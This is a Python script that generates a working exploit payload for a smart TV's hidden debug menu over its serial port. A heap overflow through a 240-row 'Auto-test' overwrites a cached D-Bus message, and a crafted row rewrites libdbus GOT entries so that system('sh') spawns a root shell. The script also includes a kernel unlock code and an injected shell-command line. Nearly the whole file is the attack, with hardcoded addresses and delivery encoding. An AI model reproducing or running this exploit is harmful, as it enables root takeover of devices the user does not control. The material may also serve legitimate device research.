#!/usr/bin/env python3
"""Generate the TV vddebugmenu Auto-test exploit payload.

Usage:
    ./tv_payload.py [--raw] [--no-unlock] [command ...] > payload.bin
    ./tv_payload.py --emulator "id;ls;id" > qemu_input.bin

If no command is given, the queued shell command is "id;ls;id".

By default stdout is a UART-ready stream for the TV serial port: 115200 8N1,
CR line endings, and Ctrl-V quoting for characters the TV input filter drops.
For example, with a plain host UART adapter:

    stty -F /dev/ttyUART 115200 cs8 -cstopb -parenb raw -echo
    ./tv_payload.py "id;ls;id" > /dev/ttyUART

The stream starts with the TV kernel unlock string 20175686. For reset, menu
waiting, and prompt-aware navigation, use buspirate_wrapper.py instead.

--raw emits the newline-delimited logical TV input (byte-identical to the
proven TV payload files) for comparison.
--emulator emits the same TV-style exploit path adapted to the qemu layout:
same menu count 240, same row0 D, same libdbus GOT -> system("sh\t") trigger,
but body.str=0x4328e810 and the cached DBusMessage is rebuilt at row 11/12
instead of row 239. Use emu.py to feed it with TV-like heap size and timing.
--no-unlock omits the initial 20175686 kernel unlock line in UART mode.

How it works on the TV:
- Round 1 is a warm-up Auto-test with count=1.
- Round 2 asks for 240 result rows. They overflow the tiny g_list heap
  allocation and overwrite the cached DBusMessage at
  g_list + 239*128 + 32.
- Row 239 rebuilds that message. Its header.data.str is 0x00096873, whose
  little-endian bytes at msg+4 are 73 68 09 00 = "sh\\t\\0".
- Row 0 is a 20-byte UTF-8 string D. Its D-Bus body write overwrites libdbus
  GOT slots relative to body.str=0x4328e814; D[16]=0x429087a4 installs libc
  system into _dbus_header_get_byte_order@got.
- libdbus calls that GOT entry with r0=msg+4. It reads "sh\\t\\0" as the
  command, so system("sh\\t") starts an interactive root shell on the UART.
- Lines after row 239 are consumed by that root shell. By default this script
  queues the requested command followed by "exit".
"""

import argparse
import struct
import sys

# Row 0 body string: restores the GOT slots needed before the system() call
# and installs libc system (0x429087a4) in _dbus_header_get_byte_order@got.
# The byte sequence is valid UTF-8.
ROW0 = bytes.fromhex(
    "e48da542414141f481a99442c58826f0a4879042"
)

# Fixed menu navigation:
# 5 Service Platform -> 9 CSI -> 2 Smart Interaction -> 1 Voice
# warm-up Auto test: time 1, count 1, row "A"
# attack Auto test: time 1, count 240
MENU = [
    b"5", b"9", b"2", b"1", b"3",
    b"1", b"1", b"A",
    b"3", b"1", b"240",
]


def build_message(body_str: int) -> bytes:
    """Build the cached DBusMessage fields (0x00..0x5f)."""
    msg = bytearray(0x60)
    struct.pack_into("<I", msg, 0x00, 0)              # refcount
    struct.pack_into("<I", msg, 0x04, 0x00096873)     # header.data.str -> "sh\t"
    struct.pack_into("<I", msg, 0x08, 0)              # header.data.len
    struct.pack_into("<I", msg, 0x0c, 0x1000)         # header.data.alloc
    struct.pack_into("<I", msg, 0x10, 0)
    for off in range(0x14, 0x3c, 4):                  # header fields
        struct.pack_into("<I", msg, off, 0xffffffff)
    struct.pack_into("<I", msg, 0x3c, 0x00010006)     # flags/type
    struct.pack_into("<I", msg, 0x40, body_str)       # body.str
    struct.pack_into("<I", msg, 0x44, 0)              # body.len
    struct.pack_into("<I", msg, 0x48, 0x1000)         # body.alloc
    for off in (0x4c, 0x50, 0x54, 0x58):
        struct.pack_into("<I", msg, off, 0)
    msg[0x5c:0x60] = b"\xff\xff\xff\x00"          # low 3 bytes; 0x5f = NUL
    return bytes(msg)


def build_row239() -> bytes:
    """Build the TV row that reconstructs the cached DBusMessage."""
    row = bytearray(127)
    row[0:4] = b"h9\x01\x00"                 # row239's own C string prefix
    msg = build_message(0x4328e814)            # TV body.str
    row[32:127] = msg[:0x5f]
    return bytes(row)


def build_result_rows(overrides: dict[int, bytes]):
    """Build the 240 rows shared by TV and emulator payloads."""
    rows = [ROW0]
    for i in range(1, 240):
        if i in overrides:
            rows.append(overrides[i])
        elif 55 <= i <= 61:
            rows.append(b"\x00")     # preserve DBusConnection fields
        else:
            rows.append(b"AAAA")
    return rows


def build_sections(command: str = "id;ls;id", emulator: bool = False):
    """Return (opening line, menu lines, rows, shell lines)."""
    opening = f"20089999 2>/dev/null;{command};kill -9 $PPID".encode()
    if emulator:
        # The cached DBusMessage starts at g_list + 11*128 + 64 on qemu.
        # row11 holds msg+0x00..0x3e (row terminator supplies msg+0x3f = 0).
        # row12 holds msg+0x40..0x5f; row terminator sets msg+0x60 = 0.
        msg = build_message(0x4328e810)            # emulator body.str
        overrides = {11: bytes(64) + msg[:0x3f], 12: msg[0x40:0x60]}
    else:
        overrides = {239: build_row239()}
    return opening, MENU, build_result_rows(overrides), [command.encode(), b"exit"]


def encode_text(line: bytes) -> bytes:
    """Encode one menu/shell line for the TV UART line discipline."""
    out = bytearray()
    for b in line:
        if 0x21 <= b <= 0x7E and b not in b"0123456789ABCDEF":
            out.append(0x16)  # Ctrl-V quote; TV kernel otherwise drops the byte
        out.append(b)
    out.append(0x0D)
    return bytes(out)


def encode_row(line: bytes) -> bytes:
    """Encode one binary result row; every byte is Ctrl-V quoted."""
    out = bytearray()
    for b in line:
        out.append(0x16)
        out.append(b)
    out.append(0x0D)
    return bytes(out)


def opening_reps(op: bytes) -> int:
    """Number of repeated opening copies used in one wake-up burst."""
    return max(1, min(15, 1800 // max(1, len(op))))


def build_payload(command: str = "id;ls;id", emulator: bool = False) -> bytes:
    """Return newline-delimited logical input for TV raw or qemu stdin."""
    opening, menu, rows, shell = build_sections(command, emulator=emulator)
    return b"".join(x + b"\n" for x in [opening] + menu + rows + shell)


def build_uart(command: str = "id;ls;id", unlock: bool = True) -> bytes:
    """Return the complete UART-encoded stream for the TV serial port."""
    opening, menu, rows, shell = build_sections(command)
    op = encode_text(opening)
    # Repeat the opening line so TIFADaemon cannot steal the only copy.
    reps = opening_reps(op)
    out = bytearray()
    if unlock:
        out += b"20175686\r"
    out += op * reps
    out += b"".join(encode_text(x) for x in menu)
    out += b"".join(encode_row(x) for x in rows)
    out += b"".join(encode_text(x) for x in shell)
    return bytes(out)


def main() -> None:
    ap = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("--raw", action="store_true",
                    help="emit newline-delimited logical TV input")
    ap.add_argument("--emulator", action="store_true",
                    help="emit TV-style qemu/emulator stdin payload")
    ap.add_argument("--no-unlock", action="store_true",
                    help="omit initial 20175686 unlock line in UART mode")
    ap.add_argument("command", nargs="*",
                    help="shell command to run as root (default: id;ls;id)")
    args = ap.parse_args()
    command = " ".join(args.command) if args.command else "id;ls;id"
    if args.emulator:
        data = build_payload(command, emulator=True)
    elif args.raw:
        data = build_payload(command)
    else:
        data = build_uart(command, unlock=not args.no_unlock)
        if len(data) > 4096:
            print(
                f"tv_payload: warning: UART stream is {len(data)} bytes "
                "(> 4096-byte TV input buffer); use buspirate_wrapper.py",
                file=sys.stderr,
            )
    sys.stdout.buffer.write(data)


if __name__ == "__main__":
    main()
